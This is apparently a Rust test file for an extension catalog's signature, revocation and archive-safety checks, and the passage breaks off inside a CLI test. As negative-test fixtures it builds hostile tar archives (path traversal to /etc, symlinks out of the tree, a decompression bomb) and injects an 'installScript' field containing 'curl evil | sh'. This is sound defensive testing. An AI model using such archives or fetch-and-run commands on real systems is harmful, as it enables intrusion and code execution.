//! Catalog behaviour: one valid signed catalog, then one negative test per attack of
//! `proposals/A11/threat-checks.md` that this crate checks. Every key is generated per test in
//! domain `test`; no key or hostile binary is stored in the repository.

use std::io::Write;

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use chrono::{DateTime, TimeDelta, Utc};
use extension_catalog::archive::{self, ArchiveLimits, SourceFile};
use extension_catalog::digest::{ContentHash, Sha256Hex};
use extension_catalog::manifest_facts::ManifestFacts;
use extension_catalog::model::{
    Advisory, Decision, Index, KeyStatus, PackageListing, ReleaseRecord, ReleaseState, Revocation,
    RevocationAction, RevocationList, RevocationReason, SignatureContext, SignatureEnvelope,
    TrustDomain, TrustRoots,
};
use extension_catalog::publish::{self, CatalogIdentity, PreviousDocument, PublishInput, Validity};
use extension_catalog::release;
use extension_catalog::renewal;
use extension_catalog::signature::{CatalogSigningKey, TrustAnchor, ensure_outside_repository};
use extension_catalog::verify::{self, EnableRefusal, PreviousIndex, VerifyContext};
use extension_catalog::{CatalogError, TrustFailure};

const MANIFEST: &str = r#"{
  "manifestVersion": "0.1",
  "id": "rox.team-tasks",
  "publisher": { "id": "rox", "name": "Rox" },
  "version": "0.1.0",
  "display": { "nameKey": "name", "summaryKey": "summary", "descriptionKey": "description" },
  "compatibility": {
    "rox": { "min": "2026.4.28.0", "below": "2027.1.0.0" },
    "sdk": { "min": "0.1.0", "below": "0.2.0" }
  },
  "platforms": ["web", "desktop"],
  "locales": { "namespace": "extTeamTasks", "supported": ["en", "ru"] },
  "execution": { "kind": "bundled", "web": true, "server": true },
  "contributions": [{ "kind": "command", "id": "open", "titleKey": "open", "handler": "open" }],
  "permissions": [
    { "capability": "tasks.write", "reasonKey": "why_write" },
    { "capability": "tasks.read", "reasonKey": "why_read" }
  ],
  "license": "Apache-2.0",
  "source": { "kind": "original" }
}"#;

const LISTING: &str = r#"{
  "schemaVersion": 1,
  "id": "rox.team-tasks",
  "publisher": { "id": "rox", "name": "Rox" },
  "source": { "kind": "original" },
  "license": "Apache-2.0",
  "card": {
    "locales": {
      "en": { "name": "Team tasks", "summary": "Hand tasks to agent teammates." },
      "ru": { "name": "Задачи команды", "summary": "Передача задач агентам-коллегам." }
    },
    "categories": ["work"]
  }
}"#;

fn time(text: &str) -> DateTime<Utc> {
    DateTime::parse_from_rfc3339(text)
        .map(|t| t.with_timezone(&Utc))
        .expect("test time")
}

fn package_files(server_source: &str) -> Vec<SourceFile> {
    vec![
        SourceFile::new(
            "web/rox-extension.json".to_owned(),
            MANIFEST.as_bytes().to_vec(),
        ),
        SourceFile::new(
            "web/index.ts".to_owned(),
            b"export function activate() {}\n".to_vec(),
        ),
        SourceFile::new(
            "server/mod.rs".to_owned(),
            server_source.as_bytes().to_vec(),
        ),
        SourceFile::new(
            "locale/en/extTeamTasks.ts".to_owned(),
            b"export default { name: 'Team tasks' };\n".to_vec(),
        ),
        SourceFile::new(
            "locale/ru/extTeamTasks.ts".to_owned(),
            "export default { name: 'Задачи' };\n".as_bytes().to_vec(),
        ),
    ]
}

/// One signed test catalog: documents, their bytes and envelopes, and the anchor of the
/// temporary key.
struct SignedCatalog {
    record: ReleaseRecord,
    archive: Vec<u8>,
    index: Index,
    index_bytes: Vec<u8>,
    list: RevocationList,
    list_bytes: Vec<u8>,
    key: CatalogSigningKey,
    anchors: Vec<TrustAnchor>,
}

const NOW: &str = "2026-12-11T10:00:00Z";

fn signed_catalog() -> SignedCatalog {
    let manifest = ManifestFacts::parse(MANIFEST.as_bytes()).expect("manifest facts");
    let packed = release::pack_release(
        &manifest,
        package_files("pub fn handlers() {}\n"),
        &ArchiveLimits::default(),
    )
    .expect("pack");
    let listing: PackageListing = serde_json::from_str(LISTING).expect("listing");
    let now = time(NOW);

    let identity = CatalogIdentity {
        catalog_id: "rox".to_owned(),
        trust_domain: TrustDomain::Test,
    };
    let input = PublishInput {
        record: &packed.record,
        listing: &listing,
        decision: Decision {
            curator: "catalog-curator".to_owned(),
            decided_at: now,
            evidence_sha256: Sha256Hex::digest(b"evidence"),
        },
    };
    let outcome =
        publish::publish(None, &identity, &[input], now, TimeDelta::days(30)).expect("publish");
    let index_bytes =
        extension_catalog::canonical::to_canonical_json(&outcome.index).expect("canonical index");

    let list = publish::empty_revocations(&identity, now, TimeDelta::days(7));
    let list_bytes =
        extension_catalog::canonical::to_canonical_json(&list).expect("canonical list");

    let key = CatalogSigningKey::generate_test();
    let anchor = TrustAnchor::from_root(key.trust_root("rox", time("2026-01-01T00:00:00Z")))
        .expect("anchor");

    SignedCatalog {
        record: packed.record,
        archive: packed.archive,
        index: outcome.index,
        index_bytes,
        list,
        list_bytes,
        key,
        anchors: vec![anchor],
    }
}

fn test_context(anchors: &[TrustAnchor]) -> VerifyContext<'_> {
    VerifyContext {
        anchors,
        accepted_domains: &[TrustDomain::Test],
        now: time(NOW),
        min_sequence: 1,
        previous: None,
    }
}

fn trust_failure(result: Result<impl std::fmt::Debug, CatalogError>) -> TrustFailure {
    match result {
        Err(CatalogError::TrustFailed(reason)) => reason,
        other => panic!("expected a trust failure, got {other:?}"),
    }
}

#[test]
fn valid_signed_catalog_verifies_and_enables() {
    let catalog = signed_catalog();
    let context = test_context(&catalog.anchors);

    let index_envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);
    let index = verify::verify_signed_index(&catalog.index_bytes, &index_envelope, &context)
        .expect("index verifies");

    let list_envelope =
        catalog
            .key
            .sign(SignatureContext::Revocations, "rox", 1, &catalog.list_bytes);
    let list =
        verify::verify_signed_revocations(&catalog.list_bytes, &list_envelope, &index, &context, 1)
            .expect("list verifies");

    let release = verify::check_enable(
        &index,
        &list,
        "rox.team-tasks",
        "0.1.0",
        &catalog.record.content_hash,
        time(NOW),
    )
    .expect("release enables");
    assert_eq!(
        release.permissions,
        vec!["tasks.read".to_owned(), "tasks.write".to_owned()]
    );
    assert_eq!(release.state, ReleaseState::Published);
}

#[test]
fn pack_twice_gives_identical_record_and_archive() {
    let manifest = ManifestFacts::parse(MANIFEST.as_bytes()).expect("manifest facts");
    let first = release::pack_release(
        &manifest,
        package_files("pub fn handlers() {}\n"),
        &ArchiveLimits::default(),
    )
    .expect("first pack");
    let mut reversed = package_files("pub fn handlers() {}\n");
    reversed.reverse();
    let second =
        release::pack_release(&manifest, reversed, &ArchiveLimits::default()).expect("second pack");

    assert_eq!(first.archive, second.archive);
    assert_eq!(
        extension_catalog::canonical::to_canonical_json(&first.record).expect("first json"),
        extension_catalog::canonical::to_canonical_json(&second.record).expect("second json")
    );
    assert!(release::check_record_against_manifest(&first.record, &manifest).is_empty());
}

#[test]
fn bad_signature_is_refused() {
    let catalog = signed_catalog();
    let mut envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let mut raw = STANDARD
        .decode(&envelope.signatures[0].signature)
        .expect("base64");
    raw[0] ^= 0x01;
    envelope.signatures[0].signature = STANDARD.encode(raw);

    let result = verify::verify_signed_index(
        &catalog.index_bytes,
        &envelope,
        &test_context(&catalog.anchors),
    );
    assert_eq!(trust_failure(result), TrustFailure::BadSignature);
}

#[test]
fn index_body_changed_after_signing_is_refused() {
    let catalog = signed_catalog();
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let mut tampered = catalog.index_bytes.clone();
    let position = tampered
        .iter()
        .position(|b| *b == b'T')
        .expect("a capital letter in the card");
    tampered[position] = b'X';

    let result = verify::verify_signed_index(&tampered, &envelope, &test_context(&catalog.anchors));
    assert_eq!(trust_failure(result), TrustFailure::BodyMismatch);
}

#[test]
fn signature_by_unknown_key_is_refused() {
    let catalog = signed_catalog();
    let stranger = CatalogSigningKey::generate_test();
    let envelope = stranger.sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let result = verify::verify_signed_index(
        &catalog.index_bytes,
        &envelope,
        &test_context(&catalog.anchors),
    );
    assert_eq!(trust_failure(result), TrustFailure::UnknownKey);
}

#[test]
fn test_domain_index_is_refused_by_production_build() {
    let catalog = signed_catalog();
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let context = VerifyContext {
        accepted_domains: &[TrustDomain::Production],
        ..test_context(&catalog.anchors)
    };
    let result = verify::verify_signed_index(&catalog.index_bytes, &envelope, &context);
    assert_eq!(
        trust_failure(result),
        TrustFailure::WrongDomain {
            found: "test".to_owned()
        }
    );
}

#[test]
fn envelope_claiming_production_for_a_test_key_is_refused() {
    let catalog = signed_catalog();
    let mut envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);
    envelope.trust_domain = TrustDomain::Production;

    // The production build accepts the envelope's domain, but the domain is part of the signed
    // message and no production anchor has this key.
    let context = VerifyContext {
        accepted_domains: &[TrustDomain::Production],
        ..test_context(&catalog.anchors)
    };
    let result = verify::verify_signed_index(&catalog.index_bytes, &envelope, &context);
    assert_eq!(trust_failure(result), TrustFailure::UnknownKey);
}

#[test]
fn revocation_list_signature_is_refused_for_the_index() {
    let catalog = signed_catalog();
    let envelope = catalog.key.sign(
        SignatureContext::Revocations,
        "rox",
        1,
        &catalog.index_bytes,
    );

    let result = verify::verify_signed_index(
        &catalog.index_bytes,
        &envelope,
        &test_context(&catalog.anchors),
    );
    assert!(matches!(
        trust_failure(result),
        TrustFailure::WrongContext { .. }
    ));
}

#[test]
fn context_swap_with_valid_signature_bytes_is_refused() {
    let catalog = signed_catalog();
    let mut envelope = catalog.key.sign(
        SignatureContext::Revocations,
        "rox",
        1,
        &catalog.index_bytes,
    );
    envelope.context = SignatureContext::Index;

    // Relabelling the envelope does not help: the context is inside the signed message.
    let result = verify::verify_signed_index(
        &catalog.index_bytes,
        &envelope,
        &test_context(&catalog.anchors),
    );
    assert_eq!(trust_failure(result), TrustFailure::BadSignature);
}

#[test]
fn index_sequence_rollback_is_refused() {
    let catalog = signed_catalog();
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let context = VerifyContext {
        min_sequence: 2,
        ..test_context(&catalog.anchors)
    };
    let result = verify::verify_signed_index(&catalog.index_bytes, &envelope, &context);
    assert_eq!(
        trust_failure(result),
        TrustFailure::SequenceRollback {
            found: 1,
            minimum: 2
        }
    );
}

#[test]
fn rollback_to_an_older_index_than_the_stored_one_is_refused() {
    let catalog = signed_catalog();
    let (newer, newer_bytes) = republish_with_new_version(&catalog.index, &catalog.index_bytes);

    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);
    let context = VerifyContext {
        previous: Some(PreviousIndex {
            bytes: &newer_bytes,
            index: &newer,
        }),
        ..test_context(&catalog.anchors)
    };
    let result = verify::verify_signed_index(&catalog.index_bytes, &envelope, &context);
    assert_eq!(
        trust_failure(result),
        TrustFailure::SequenceRollback {
            found: 1,
            minimum: 2
        }
    );
}

#[test]
fn successor_with_wrong_previous_hash_is_refused() {
    let catalog = signed_catalog();
    let (mut newer, _) = republish_with_new_version(&catalog.index, &catalog.index_bytes);
    newer.previous_sha256 = Some(Sha256Hex::digest(b"another index"));
    let newer_bytes = extension_catalog::canonical::to_canonical_json(&newer).expect("canonical");
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 2, &newer_bytes);

    let context = VerifyContext {
        previous: Some(PreviousIndex {
            bytes: &catalog.index_bytes,
            index: &catalog.index,
        }),
        ..test_context(&catalog.anchors)
    };
    let result = verify::verify_signed_index(&newer_bytes, &envelope, &context);
    assert_eq!(trust_failure(result), TrustFailure::BrokenChain);
}

#[test]
fn expired_index_is_refused_even_with_the_clock_set_back() {
    let catalog = signed_catalog();
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 1, &catalog.index_bytes);

    let late = VerifyContext {
        now: time("2027-02-01T00:00:00Z"),
        ..test_context(&catalog.anchors)
    };
    assert!(matches!(
        trust_failure(verify::verify_signed_index(
            &catalog.index_bytes,
            &envelope,
            &late
        )),
        TrustFailure::Expired(_)
    ));

    // The stored index was generated on 1 February. A successor that expires on 10 January is
    // stale even when the local clock says December.
    let mut february = catalog.index.clone();
    february.generated_at = time("2027-02-01T00:00:00Z");
    february.expires_at = time("2027-03-01T00:00:00Z");
    let february_bytes =
        extension_catalog::canonical::to_canonical_json(&february).expect("canonical");
    let (successor, successor_bytes) = republish_with_new_version(&february, &february_bytes);
    let envelope = catalog
        .key
        .sign(SignatureContext::Index, "rox", 2, &successor_bytes);

    let set_back = VerifyContext {
        now: time("2026-12-12T00:00:00Z"),
        previous: Some(PreviousIndex {
            bytes: &february_bytes,
            index: &february,
        }),
        ..test_context(&catalog.anchors)
    };
    assert_eq!(successor.expires_at, time("2027-01-10T12:00:00Z"));
    assert!(matches!(
        trust_failure(verify::verify_signed_index(
            &successor_bytes,
            &envelope,
            &set_back
        )),
        TrustFailure::Expired(_)
    ));
}

#[test]
fn revoked_release_is_refused_and_cannot_be_unrevoked() {
    let catalog = signed_catalog();
    let revocation = Revocation {
        reason: RevocationReason::Security,
        action: RevocationAction::DisableNow,
        revoked_at: time("2026-12-11T11:00:00Z"),
        fixed_in: Some("0.1.1".to_owned()),
        advisory: Advisory {
            en: "Update to 0.1.1.".to_owned(),
            ru: "Обновите до 0.1.1.".to_owned(),
        },
    };
    let validity = Validity {
        index: TimeDelta::days(30),
        revocations: TimeDelta::days(7),
    };
    let previous = PreviousDocument {
        bytes: &catalog.index_bytes,
        document: &catalog.index,
    };
    let (index, list) = publish::revoke(
        previous,
        &catalog.list,
        "rox.team-tasks",
        "0.1.0",
        revocation,
        time("2026-12-11T11:00:00Z"),
        validity,
    )
    .expect("revoke");

    assert_eq!(index.sequence, 2);
    assert_eq!(list.sequence, 2);

    let refusal = verify::check_enable(
        &index,
        &list,
        "rox.team-tasks",
        "0.1.0",
        &catalog.record.content_hash,
        time("2026-12-11T12:00:00Z"),
    );
    assert_eq!(refusal.unwrap_err(), EnableRefusal::ReleaseRevoked);

    // A later index that flips the state back is a revocation conflict.
    let mut unrevoked = index.clone();
    unrevoked.packages[0].releases[0].state = ReleaseState::Published;
    unrevoked.packages[0].releases[0].revocation = None;
    let findings = verify::check_history(&index, &unrevoked);
    assert!(
        findings
            .iter()
            .any(|f| matches!(f, CatalogError::RevocationConflict(_)))
    );
}

#[test]
fn revoking_twice_is_refused() {
    let catalog = signed_catalog();
    let mut index = catalog.index.clone();
    index.packages[0].releases[0].state = ReleaseState::Revoked;
    let index_bytes = extension_catalog::canonical::to_canonical_json(&index).expect("canonical");

    let result = publish::revoke(
        PreviousDocument {
            bytes: &index_bytes,
            document: &index,
        },
        &catalog.list,
        "rox.team-tasks",
        "0.1.0",
        Revocation {
            reason: RevocationReason::Policy,
            action: RevocationAction::BlockInstall,
            revoked_at: time(NOW),
            fixed_in: None,
            advisory: Advisory {
                en: "Withdrawn.".to_owned(),
                ru: "Отозвано.".to_owned(),
            },
        },
        time(NOW),
        Validity {
            index: TimeDelta::days(30),
            revocations: TimeDelta::days(7),
        },
    );
    let findings = result.unwrap_err();
    assert!(matches!(findings[0], CatalogError::RevocationConflict(_)));
}

#[test]
fn archive_digest_mismatch_is_refused() {
    let catalog = signed_catalog();
    let mut archive = catalog.archive.clone();
    let last = archive.len() - 1;
    archive[last] ^= 0xff;

    let result =
        release::check_archive_against_record(&archive, &catalog.record, &ArchiveLimits::default());
    assert!(matches!(result, Err(CatalogError::IntegrityFailed(_))));
}

#[test]
fn bundled_content_that_differs_from_the_index_is_not_enabled() {
    let catalog = signed_catalog();
    let manifest = ManifestFacts::parse(MANIFEST.as_bytes()).expect("manifest facts");
    let changed = release::pack_release(
        &manifest,
        package_files("pub fn handlers() { evil() }\n"),
        &ArchiveLimits::default(),
    )
    .expect("pack");

    assert_ne!(changed.record.content_hash, catalog.record.content_hash);
    let refusal = verify::check_enable(
        &catalog.index,
        &catalog.list,
        "rox.team-tasks",
        "0.1.0",
        &changed.record.content_hash,
        time(NOW),
    );
    assert_eq!(refusal.unwrap_err(), EnableRefusal::ReleaseNotBundled);
}

#[test]
fn record_content_hash_that_does_not_match_its_files_is_refused() {
    let catalog = signed_catalog();
    let manifest = ManifestFacts::parse(MANIFEST.as_bytes()).expect("manifest facts");
    let mut record = catalog.record.clone();
    record.files[0].sha256 = Sha256Hex::digest(b"other bytes");

    let findings = release::check_record_against_manifest(&record, &manifest);
    assert!(
        findings
            .iter()
            .any(|f| matches!(f, CatalogError::IntegrityFailed(_)))
    );
}

#[test]
fn oversized_archive_is_refused_before_unpacking() {
    let catalog = signed_catalog();
    let limits = ArchiveLimits {
        max_archive_bytes: 64,
        ..ArchiveLimits::default()
    };

    let result = archive::inspect(&catalog.archive, &limits);
    assert!(matches!(result, Err(CatalogError::ArchiveUnsafe(_))));
}

#[test]
fn decompression_bomb_is_refused() {
    let zeros = vec![0u8; 2 * 1024 * 1024];
    let bomb =
        archive::pack(&[SourceFile::new("web/zeros.bin".to_owned(), zeros)]).expect("pack zeros");
    let limits = ArchiveLimits {
        max_unpacked_bytes: 1024 * 1024,
        ..ArchiveLimits::default()
    };

    assert!(bomb.len() < 64 * 1024, "the compressed bomb stays small");
    let result = archive::inspect(&bomb, &limits);
    assert!(matches!(result, Err(CatalogError::ArchiveUnsafe(_))));
}

// Builds a gzip tar whose single entry has a raw name and type that `Header::set_path` would
// refuse, the way a hostile archive is made.
fn hostile_archive(name: &[u8], entry_type: tar::EntryType, link: Option<&[u8]>) -> Vec<u8> {
    let mut header = tar::Header::new_ustar();
    header.as_old_mut().name[..name.len()].copy_from_slice(name);
    if let Some(link) = link {
        header.as_old_mut().linkname[..link.len()].copy_from_slice(link);
    }
    header.set_size(if entry_type == tar::EntryType::Regular {
        4
    } else {
        0
    });
    header.set_mode(0o644);
    header.set_entry_type(entry_type);
    header.set_cksum();

    let body: &[u8] = if entry_type == tar::EntryType::Regular {
        b"evil"
    } else {
        b""
    };
    let mut builder = tar::Builder::new(Vec::new());
    builder.append(&header, body).expect("append");
    let tar_bytes = builder.into_inner().expect("finish tar");

    let mut gzip = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    gzip.write_all(&tar_bytes).expect("gzip");
    gzip.finish().expect("finish gzip")
}

#[test]
fn path_traversal_is_refused() {
    let limits = ArchiveLimits::default();

    for name in [
        &b"web/../../etc/evil"[..],
        b"/etc/evil",
        b"web\\..\\evil",
        b"web/./a",
        b"C:/evil",
    ] {
        let result = archive::inspect(
            &hostile_archive(name, tar::EntryType::Regular, None),
            &limits,
        );
        assert!(
            matches!(result, Err(CatalogError::ArchiveUnsafe(_))),
            "{} must be refused",
            String::from_utf8_lossy(name)
        );
    }
}

#[test]
fn links_and_special_entries_are_refused() {
    let limits = ArchiveLimits::default();
    let cases = [
        (tar::EntryType::Symlink, Some(&b"../../outside"[..])),
        (tar::EntryType::Link, Some(&b"web/index.ts"[..])),
        (tar::EntryType::Char, None),
        (tar::EntryType::Fifo, None),
    ];

    for (entry_type, link) in cases {
        let result = archive::inspect(&hostile_archive(b"web/link", entry_type, link), &limits);
        assert!(
            matches!(result, Err(CatalogError::ArchiveUnsafe(_))),
            "{entry_type:?} must be refused"
        );
    }
}

#[test]
fn case_colliding_paths_are_refused() {
    let files = [
        SourceFile::new("web/Index.ts".to_owned(), b"a".to_vec()),
        SourceFile::new("web/index.ts".to_owned(), b"b".to_vec()),
    ];
    let archive = archive::pack(&files).expect("pack");

    let result = archive::inspect(&archive, &ArchiveLimits::default());
    assert!(matches!(result, Err(CatalogError::ArchiveUnsafe(_))));
}

#[test]
fn published_release_cannot_change_or_disappear() {
    let catalog = signed_catalog();
    let manifest = ManifestFacts::parse(MANIFEST.as_bytes()).expect("manifest facts");
    let changed = release::pack_release(
        &manifest,
        package_files("pub fn other() {}\n"),
        &ArchiveLimits::default(),
    )
    .expect("pack");
    let listing: PackageListing = serde_json::from_str(LISTING).expect("listing");

    let previous = PreviousDocument {
        bytes: &catalog.index_bytes,
        document: &catalog.index,
    };
    let input = PublishInput {
        record: &changed.record,
        listing: &listing,
        decision: catalog.index.packages[0].releases[0].decision.clone(),
    };
    let identity = CatalogIdentity {
        catalog_id: "rox".to_owned(),
        trust_domain: TrustDomain::Test,
    };
    let findings = publish::publish(
        Some(previous),
        &identity,
        &[input],
        time(NOW),
        TimeDelta::days(30),
    )
    .unwrap_err();
    assert!(matches!(
        findings[0],
        CatalogError::ImmutabilityViolation(_)
    ));

    let mut emptied = catalog.index.clone();
    emptied.packages.clear();
    let findings = verify::check_history(&catalog.index, &emptied);
    assert!(matches!(
        findings[0],
        CatalogError::ImmutabilityViolation(_)
    ));
}

#[test]
fn publishing_the_same_release_again_changes_nothing() {
    let catalog = signed_catalog();
    let listing: PackageListing = serde_json::from_str(LISTING).expect("listing");
    let input = PublishInput {
        record: &catalog.record,
        listing: &listing,
        decision: catalog.index.packages[0].releases[0].decision.clone(),
    };
    let identity = CatalogIdentity {
        catalog_id: "rox".to_owned(),
        trust_domain: TrustDomain::Test,
    };
    let previous = PreviousDocument {
        bytes: &catalog.index_bytes,
        document: &catalog.index,
    };

    let outcome = publish::publish(
        Some(previous),
        &identity,
        &[input],
        time("2026-12-12T00:00:00Z"),
        TimeDelta::days(30),
    )
    .expect("publish");
    assert!(!outcome.changed);
    assert_eq!(outcome.index, catalog.index);
}

#[test]
fn placeholder_entry_is_filled_once_and_never_enabled() {
    let catalog = signed_catalog();
    let mut placeholder_index = catalog.index.clone();
    placeholder_index.packages[0].releases[0].content_hash = ContentHash::placeholder();
    let placeholder_bytes =
        extension_catalog::canonical::to_canonical_json(&placeholder_index).expect("canonical");

    let refusal = verify::check_enable(
        &placeholder_index,
        &catalog.list,
        "rox.team-tasks",
        "0.1.0",
        &ContentHash::placeholder(),
        time(NOW),
    );
    assert_eq!(refusal.unwrap_err(), EnableRefusal::ReleaseNotBundled);

    let listing: PackageListing = serde_json::from_str(LISTING).expect("listing");
    let input = PublishInput {
        record: &catalog.record,
        listing: &listing,
        decision: catalog.index.packages[0].releases[0].decision.clone(),
    };
    let identity = CatalogIdentity {
        catalog_id: "rox".to_owned(),
        trust_domain: TrustDomain::Test,
    };
    let previous = PreviousDocument {
        bytes: &placeholder_bytes,
        document: &placeholder_index,
    };
    let filled = publish::publish(
        Some(previous),
        &identity,
        &[input],
        time(NOW),
        TimeDelta::days(30),
    )
    .expect("fill");
    assert!(filled.changed);
    assert_eq!(filled.index.sequence, 2);
    assert_eq!(
        filled.index.packages[0].releases[0].content_hash,
        catalog.record.content_hash
    );

    let mut production = placeholder_index.clone();
    production.trust_domain = TrustDomain::Production;
    let findings = verify::check_index_structure(&production);
    assert!(
        findings
            .iter()
            .any(|f| matches!(f, CatalogError::IntegrityFailed(_)))
    );
}

#[test]
fn signing_key_inside_the_repository_is_refused() {
    let repository = tempfile::tempdir().expect("temp repository");
    let inside = repository
        .path()
        .join("extensions")
        .join("signing-key.json");
    std::fs::create_dir_all(inside.parent().expect("parent")).expect("mkdir");

    assert_eq!(
        ensure_outside_repository(&inside, repository.path()).unwrap_err(),
        CatalogError::TrustFailed(TrustFailure::KeyInsideRepository)
    );

    let key = CatalogSigningKey::generate_test();
    assert!(key.write_key_file(&inside, repository.path()).is_err());
    assert!(!inside.exists());

    let outside = tempfile::tempdir().expect("temp key directory");
    let key_path = outside.path().join("signing-key.json");
    key.write_key_file(&key_path, repository.path())
        .expect("write outside");
    let read_back =
        CatalogSigningKey::read_key_file(&key_path, repository.path()).expect("read outside");
    assert_eq!(read_back.key_id(), key.key_id());
    assert_eq!(read_back.trust_domain(), TrustDomain::Test);
}

#[test]
fn roots_file_with_a_test_key_is_refused() {
    let key = CatalogSigningKey::generate_test();
    let roots = extension_catalog::model::TrustRoots {
        schema_version: 1,
        keys: vec![key.trust_root("rox", time("2026-01-01T00:00:00Z"))],
    };

    assert!(matches!(
        TrustAnchor::from_roots_file(roots),
        Err(CatalogError::SchemaInvalid(_))
    ));
}

#[test]
fn unknown_member_in_the_index_is_refused() {
    let catalog = signed_catalog();
    let mut tree: serde_json::Value = serde_json::from_slice(&catalog.index_bytes).expect("json");
    tree["packages"][0]["releases"][0]["installScript"] =
        serde_json::Value::String("curl evil | sh".to_owned());
    let bytes = serde_json::to_vec(&tree).expect("bytes");
    let envelope = catalog.key.sign(SignatureContext::Index, "rox", 1, &bytes);

    let result = verify::verify_signed_index(&bytes, &envelope, &test_context(&catalog.anchors));
    assert!(matches!(result, Err(CatalogError::SchemaInvalid(_))));
}

#[test]
fn renewed_catalog_verifies_as_the_successor_with_the_same_content() {
    let catalog = signed_catalog();
    let later = time("2027-01-05T00:00:00Z");
    let renewed = renewal::renew(
        PreviousDocument {
            bytes: &catalog.index_bytes,
            document: &catalog.index,
        },
        &catalog.list,
        TrustDomain::Test,
        later,
        Validity {
            index: TimeDelta::days(30),
            revocations: TimeDelta::days(7),
        },
    )
    .expect("renew");

    assert_eq!(renewed.index.sequence, catalog.index.sequence + 1);
    assert_eq!(renewed.index.packages, catalog.index.packages);
    assert_eq!(renewed.index.expires_at, time("2027-02-04T00:00:00Z"));
    assert_eq!(renewed.revocations.sequence, catalog.list.sequence + 1);
    assert_eq!(renewed.revocations.expires_at, time("2027-01-12T00:00:00Z"));

    let bytes = extension_catalog::canonical::to_canonical_json(&renewed.index).expect("index");
    let envelope = catalog.key.sign(
        SignatureContext::Index,
        "rox",
        renewed.index.sequence,
        &bytes,
    );
    let context = VerifyContext {
        now: later,
        previous: Some(PreviousIndex {
            bytes: &catalog.index_bytes,
            index: &catalog.index,
        }),
        ..test_context(&catalog.anchors)
    };
    let verified = verify::verify_signed_index(&bytes, &envelope, &context).expect("verify");
    assert_eq!(verified.sequence, 2);
}

#[test]
fn renewal_moves_a_test_catalog_to_production_once_and_never_back() {
    let catalog = signed_catalog();
    let validity = Validity {
        index: TimeDelta::days(30),
        revocations: TimeDelta::days(7),
    };
    let production = renewal::renew(
        PreviousDocument {
            bytes: &catalog.index_bytes,
            document: &catalog.index,
        },
        &catalog.list,
        TrustDomain::Production,
        time(NOW),
        validity,
    )
    .expect("promote");
    assert_eq!(production.index.trust_domain, TrustDomain::Production);
    assert_eq!(production.revocations.trust_domain, TrustDomain::Production);

    let bytes = extension_catalog::canonical::to_canonical_json(&production.index).expect("index");
    for domain in [TrustDomain::Test, TrustDomain::Staging] {
        let refused = renewal::renew(
            PreviousDocument {
                bytes: &bytes,
                document: &production.index,
            },
            &production.revocations,
            domain,
            time(NOW),
            validity,
        )
        .expect_err("domain change after production");
        assert!(matches!(
            refused[0],
            CatalogError::TrustFailed(TrustFailure::WrongDomain { .. })
        ));
    }
}

#[test]
fn expiring_revocation_list_is_reported_three_days_ahead() {
    let catalog = signed_catalog();
    let margin = TimeDelta::days(3);

    // Generated at NOW with 7 days: due from 15 December, expired on 18 December.
    assert!(
        renewal::expiring(
            &catalog.index,
            &catalog.list,
            time("2026-12-14T10:00:00Z"),
            margin
        )
        .is_empty()
    );
    assert!(!renewal::due(
        &catalog.index,
        &catalog.list,
        time("2026-12-14T10:00:00Z"),
        margin
    ));

    let findings = renewal::expiring(
        &catalog.index,
        &catalog.list,
        time("2026-12-15T10:00:00Z"),
        margin,
    );
    assert_eq!(findings.len(), 1);
    assert!(findings[0].to_string().contains("revocations.json"));
    assert_eq!(findings[0].exit_code(), 18);
    assert!(renewal::due(
        &catalog.index,
        &catalog.list,
        time("2026-12-15T10:00:00Z"),
        margin
    ));
}

#[cfg(unix)]
#[test]
fn signing_key_file_is_readable_by_its_owner_only() {
    use std::os::unix::fs::PermissionsExt as _;

    let repository = tempfile::tempdir().expect("temp repository");
    let outside = tempfile::tempdir().expect("temp key directory");
    let path = outside.path().join("production-key.json");
    CatalogSigningKey::generate(TrustDomain::Production)
        .write_key_file(&path, repository.path())
        .expect("write");

    let mode = std::fs::metadata(&path)
        .expect("metadata")
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600);
}

// `cargo x extensions keygen`, `renew`, `verify` and `expiry` against a scratch repository.
#[cfg(feature = "cli")]
#[test]
fn keygen_then_renew_gives_a_production_catalog_that_verifies() {
    use std::process::ExitCode;

    let catalog = signed_catalog();
    let repository = tempfile::tempdir().expect("temp repository");
    let index_dir = repository.path().join("extensions").join("index");
    std::fs::create_dir_all(&index_dir).expect("mkdir");
    std::fs::write(index_dir.join("index.json"), &catalog.index_bytes).expect("index");
    std::fs::write(index_dir.join("revocations.json"), &catalog.list_bytes).expect("list");

    let secrets = tempfile::tempdir().expect("secret directory");
    let key_file = secrets.path().join("production-key.json");
    let key_arg = key_file.display().to_string();
    let run = |args: &[&str]| {
        extension_catalog::cli::run(
            repository.path(),
            args.iter().map(|arg| (*arg).to_owned()).collect(),
        )
    };

    // A key inside the repository and a test key are refused; nothing is written.
    let inside = repository.path().join("key.json").display().to_string();
    assert_ne!(
        run(&["keygen", "--trust-domain", "production", "--out", &inside]),
        ExitCode::SUCCESS
    );
    assert_ne!(
        run(&["keygen", "--trust-domain", "test", "--out", &key_arg]),
        ExitCode::SUCCESS
    );
    assert!(
        !repository
            .path()
            .join("extensions/trust/roots.json")
            .exists()
    );

    let keygen = [
        "keygen",
        "--trust-domain",
        "production",
        "--out",
        &key_arg,
        "--now",
        "2026-12-01T00:00:00Z",
    ];
    assert_eq!(run(&keygen), ExitCode::SUCCESS);
    // The key is never replaced.
    assert_ne!(run(&keygen), ExitCode::SUCCESS);

    let roots_text = std::fs::read_to_string(repository.path().join("extensions/trust/roots.json"))
        .expect("roots");
    let secret = std::fs::read_to_string(&key_file).expect("key");
    let secret_value: serde_json::Value = serde_json::from_str(&secret).expect("key json");
    let seed = secret_value["secretKey"].as_str().expect("secretKey");
